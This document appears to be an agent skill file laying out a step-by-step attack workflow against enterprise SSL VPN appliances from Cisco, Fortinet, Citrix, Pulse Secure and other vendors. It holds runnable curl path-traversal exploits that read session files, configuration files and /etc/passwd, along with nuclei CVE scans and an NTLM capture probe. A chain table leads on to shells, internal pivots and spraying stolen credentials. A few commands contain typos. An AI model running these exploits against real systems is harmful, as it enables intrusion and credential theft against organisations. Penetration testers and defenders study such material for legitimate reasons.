---
name: enterprise-vpn-attack
description: "External SSL VPN / remote-access appliance attack matrix — Cisco ASA/AnyConnect, Fortinet FortiGate/FortiOS, Citrix NetScaler/ADC, Palo Alto GlobalProtect, Pulse Secure / Ivanti Connect Secure, SonicWall, F5 Big-IP. Version fingerprinting, CVE matrix (2018-2026), AAA backend identification, default credentials, configuration-disclosure paths, pre-auth RCE/SSRF/path-traversal exploits. Built from authorized-engagement Cisco ASA testing plus 2024-2026 enterprise VPN CVE landscape. Use whenever target's perimeter exposes SSL VPN appliance or remote-access gateway — most common initial-access points in 2024-2026 actor TTPs."
sources: authorized-engagement, public-advisories, cisa-kev
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "`+CSCOE+/logon.html` path, `vpn.*`/`remote.*` subdomains, Port 443 VPN login with `webvpn=`/`SVPNCOOKIE=` cookie, TCP 8443/4443 VPN management"
  - "Vendor-specific headers: `Server: NetScaler`, `X-Frame-Options: SAMEORIGIN` (Cisco), missing server header (Fortinet)"
  - "SAML SP metadata reachable: `/ +CSCOE+/saml/sp/metadata`, `/remote/saml/metadata`, `/saml/login`
requires:
  - "Target serves HTML SSL VPN login with authenticated remote-access capabilities"
  - "Network connectivity to VPN appliance on port 443/8443"
  - "Ability to send HTTP requests with custom Host headers"
  - "Access to vendor-specific CVE exploit templates (nuclei)"skip_if:
  - "Target is API-only JSON service (no HTML VPN login)"
  - "VPN appliance behind Cloudflare/WAF blocking probe paths"
  - "No SSL VPN indicators in reconnaissance (no `webvpn=`, no VPN-specific cookies)"related_skills:
  hunt-saml: "SAML SP misconfiguration persists even on patched appliances — chain to XSW/assertion-replay"
  hunt-rce: "VPN CVEs provide pre-auth RCE primitives — chain to arbitrary file write/web-shell"
  m365-entra-attack: "When AAA backend is Entra/SAML, pivot to credential spray strategy"

## GRAPH

### 1. VENDOR_FINGERPRINT
type: probe
action: "Identify VPN vendor via distinctive paths/cookies"
run: |
  curl -skI "https://$TARGET/+CSCOE+/logon.html" 2>&1 | head -3
  curl -skI "https://$TARGET/remote/login" 2>&1 | head -3
  curl -skI "https://$TARGET/" 2>&1 | head-3
pass: "Vendor matched: Cisco/Fortinet/Citrix/PaloAlto/Pulse/F5 via path or cookie"
  → 2. CHECK_VERSION
fail: "No VPN indicators found" → 5. NOT_VULNERABLE
note: "Fingerprint before CVE testing — prevents wasted exploit attempts"

### 2. CHECK_VERSION
type: detect
action: "Extract version or build info"
run: |
  case "$VENDOR" in
    cisco) curl -sk "https://$TARGET/+CSCOE+/saml/sp/metadata" | grep -oE 'AnyConnect[^<]*' || true ;;
    fortinet) curl -sk --path-as-is "https://$TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" | head -5 ;;
    citrix) curl -sk "https://$TARGET/vpn/index.html" | grep -oE 'NetScaler/[0-9.]+' ;;
    pulse) curl -sk "https://$TARGET/dana-na/auth/url_default/welcome.cgi" | grep -oE 'Pulse Connect Secure[^<]*' ;;
  esac
pass: "Version/build identified or vulnerable path accessible"
  → 3. CVE_SCAN
fail: "Version extraction blocked" → 4. AAA_ENUM
note: "Even partial version helps target CVE selection"

### 3. CVE_SCAN
type: exploit
action: "Run nuclei CVE templates against identified vendor"
run: |
  nuclei -u https://$TARGET/ -tags vpn,$VENDOR -severity high,critical -rl 3
pass: "CVE template matches found (RCE/file read/auth bypass)"
  → 4. EXPLOIT_CONFIRM
fail: "No CVE matches" → 6. MANUAL_PROBE
note: "Fast triage; do not run disruptive exploits yet"

### 4. EXPLOIT_CONFIRM
type: probe
action: "Confirm CVE vulnerability with non-destructive test"
run: |
  case "$VENDOR" in
    cisco) curl -sk --path-as-is "https://$TARGET/+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest" | head -5 ;;
    fortinet) curl -sk --path-asis "https://$TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" | wc -c ;;
    citrix) curl -sk --path-as-is "https://$TARGET/vpn/../vpns/cfg/smb.conf" | head -5 ;;
    pulse) curl -sk --path-as-is "https://$TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/" | head -5 ;;
  esac
pass: "Vulnerable endpoint responds with data (file content/config)"
  → 7. WRITE_FINDING
fail: "Endpoint returns 404/403" → 6. MANUAL_PROBE
note: "Confirm before full exploit; some CVEs require specific headers"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "No VPN appliance or indicators found. Record and move on."

### 6. MANUAL_PROBE
type: probe
action: "Manual probing when automated fails"
run: |
  # SAML metadata check
  curl -sk "https://$TARGET/+CSCOE+/saml/sp/metadata" -o /dev/null -w "%{http_code}"
  # NTLM capture attempt
  curl -sk -H "Authorization: NTLM TlRMTVNTUAAB" "https://$TARGET/" -o /dev/null -w "%{http_code}"
pass: "SAML metadata reachable or NTLM response captured"
  → 7. WRITE_FINDING
fail: "All probes fail" → 5. NOT_VULNERABLE
note: "Manual intel gathering for stubborn targets"

### 7. WRITE_FINDING
type: report
severity: Medium
  title: "VPN Appliance — $VENDOR $CVE/exploit detected"
  evidence:
    - "Vendor fingerprint screenshots (headers/response snippets)"
    - "CVE confirmation output (nuclei match or manual exploit response)"
    - "Version/build info from probe responses"
    - "SAML metadata if present (AAA backend intel)"
  note: "Critical if CVE allows RCE (High severity). Medium for auth bypass/info disclosure."

## VALIDATION

Before reporting, confirm ALL three:
1. Vendor identification is definitive via distinctive path/cookie/SAML metadata
2. CVE exploit test returns meaningful data (not 404/403) or nuclei finds matching template
3. Evidence collected shows vulnerable state (file content/config leak/exploit response)

False positives:
- Generic Apache server with VPN-like login but no `webvpn=`/`SVPNCOOKIE=` cookies
- Cloudflare-fronted VPN portal blocking probes — treat as NOT_VULNERABLE for this engagement
- SAML metadata alone without CVE = not a finding (requires separate hunt-saml skill)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| VPN appliance auth bypass (Cisco CVE-2023-20269) | hunt-rce | Privilege escalation from unauthenticated to admin shell via web interface |
| VPN appliance RCE (Fortinet CVE-2024-21762) | hunt-rci | Direct shell on internal network from internet |
| VPN SAML SP misconfiguration | hunt-saml | Bypass MFA/password requirements for VPN access |
| VPN credentials extracted | m365-entra-attack | Spray extracted credentials against Entra/SAML-protected services |
| VPN appliance config dump | vmware-vcenter-attack | Pivot to internal vCenter from extracted LDAP/RADIUS configs |

## REFERENCES

- Vendor fingerprinting guides: Cisco ASA AnyConnect, Fortinet FortiOS SSL-VPN, Citrix NetScaler Gateway
- CVE databases: NVD, CISA KEV catalog, Project Zero research
- Nuclei templates: vpn/cisco-asa, fortinet, citrix, pulse-secure, palo-alto
- SAML exploitation: hunt-saml skill documentation
- Related skills: hunt-rce, hunt-saml, m365-entra-attack, vmware-vcenter-attack